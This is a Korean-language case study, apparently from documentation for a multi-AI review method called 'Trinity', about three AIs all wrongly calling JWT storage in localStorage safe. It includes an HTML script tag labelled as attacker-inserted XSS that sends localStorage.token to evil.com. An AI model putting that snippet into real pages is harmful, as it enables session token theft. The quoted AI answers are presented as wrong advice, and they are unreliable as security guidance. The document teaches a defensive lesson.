# 실패 사례: Common-mode Failure — JWT localStorage 보안

**프로토콜:** ORACLE (Type A)
**결과:** 실패 — 세 AI 모두 동일한 편향된 답변 제공
**관련 섹션:** 본문 11.8 "Trinity가 작동하지 않는 조건 — 구조적 실패 조건"

---

## 상황

개발자가 JWT 토큰을 localStorage에 저장하는 방식의 보안 여부를 ORACLE 모드로 검토했다.

**질문:** "JWT 인증에서 localStorage 저장은 안전한가?"

---

## R1 — 세 AI의 독립 답변

**AI-A:** "HTTPS 환경이라면 일반적으로 안전합니다."

**AI-B:** "현대 브라우저 보안 정책 덕분에 위험이 낮습니다."

**AI-C:** "대부분의 웹앱은 localStorage 기반 JWT를 사용합니다."

---

## 무엇이 잘못되었는가

세 AI가 동일한 결론을 냈다. CRI 전처리 규칙 1 발동 조건(Round 1 즉시 전원 동의)에 해당한다.

**실제 문제:**

```html
<!-- 공격자가 삽입한 XSS 코드 -->
<script>
fetch("https://evil.com/steal?token=" + localStorage.token)
</script>
```

XSS(Cross-Site Scripting) 공격으로 JWT가 즉각 탈취된다.
보안 업계의 권고는 HttpOnly 쿠키 사용이며, localStorage는 XSS에 취약하다.

---

## 왜 Trinity가 실패했는가

세 AI가 공유한 것:
- 동일한 인터넷 학습 데이터 (localStorage 사용이 일반적이라는 패턴)
- 유사한 RLHF 정렬 방향
- 웹 개발 생태계의 보편적 관행에 대한 동일한 편향

**Provider independence ≠ True epistemic independence**

제공자가 다르더라도, 동일한 인터넷 데이터와 공통 개발 문화에서 학습한 경우
편향을 공유할 수 있다.

---

## 교훈 및 대응 방안

이 사례는 Trinity Engineering의 핵심 한계를 보여준다:

> **합의 = 진실이 아니다.**
> 공통 편향이 있을 때, 합의는 오히려 오류를 증폭시킬 수 있다.

**이 상황에서의 적절한 대응:**
1. CRI 전처리 규칙 1 발동 → 재검토 요청
2. 보안 전문가(인간) 추가 검토
3. Symbolic static analysis 도구 병행 (비-LLM 검증)
4. "반드시 반대 의견을 찾아라" 프롬프트로 강제 적대적 검토

**이 조건에서 Trinity를 사용하지 않아야 하는 경우:**
- 세 AI 모두 동일 편향을 가진다고 의심되는 주제
- Round 1에서 즉각 전원 동의가 발생한 경우 (CRI 경고 발동)

---

*사례 작성: ChatGPT (GPT) 하청, L1_Claude_260522 검토*
*docs/examples/common_mode_failure.md*
